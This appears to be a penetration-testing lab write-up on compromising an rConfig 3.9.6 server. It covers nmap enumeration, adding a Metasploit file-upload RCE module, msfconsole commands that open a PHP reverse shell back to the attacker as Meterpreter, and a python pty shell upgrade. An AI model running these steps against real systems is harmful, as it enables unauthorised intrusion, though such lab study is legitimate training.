# 🐧 Infiltrating Unix/Linux (rConfig 3.9.6 Case Study)

## 1. Enumeration & Finding the App
1. **Service & Version Scan:**
   ```bash
   nmap -sC -sV <TARGET_IP>
   ```
   * **What we found:** CentOS Linux, Apache 2.4.6, PHP 7.2.34, ports `21` (FTP), `22` (SSH), `80/443` (HTTP/HTTPS), `3306` (MySQL).
2. **Browser Check:**
   * Open `https://<TARGET_IP>` → Found **rConfig 3.9.6** (Network Configuration Management tool).

## 2. Finding & Adding Missing Metasploit Exploits
* **Search inside MSF:**
  ```bash
  msfconsole
  search rconfig
  ```
* **If exploit is missing in local MSF:**
  1. Search GitHub: `rConfig 3.9.6 exploit metasploit github`
  2. Download/copy the `.rb` (Ruby) exploit file (`rconfig_vendors_auth_file_upload_rce.rb`).
  3. Find local MSF exploits path:
     ```bash
     locate exploits
     ```
     *(Default path on Pwnbox/Kali: `/usr/share/metasploit-framework/modules/exploits/linux/http/`)*
  4. Keep Metasploit updated:
     ```bash
     sudo apt update && sudo apt install metasploit-framework
     ```

## 3. Running the Exploit
```bash
use exploit/linux/http/rconfig_vendors_auth_file_upload_rce
show options
set RHOSTS <TARGET_IP>
set LHOST tun0
exploit
```
* **What it does:** Checks version (`3.9.6`) → logs in → uploads PHP reverse shell → triggers it → deletes the PHP file → gives **Meterpreter** session.

## 4. Upgrading Non-TTY Shell to Interactive TTY Shell
When you drop into `shell` from Meterpreter, you get a limited **non-tty shell** (no prompt, `su`/`sudo` won't work).
1. **Check if Python exists:**
   ```bash
   which python
   ```
2. **Spawn TTY Shell with Python:**
   ```bash
   python -c 'import pty; pty.spawn("/bin/sh")'
   ```
   *(Now you get a prompt like `sh-4.2$` and can run `whoami` → `apache` and other interactive commands.)*
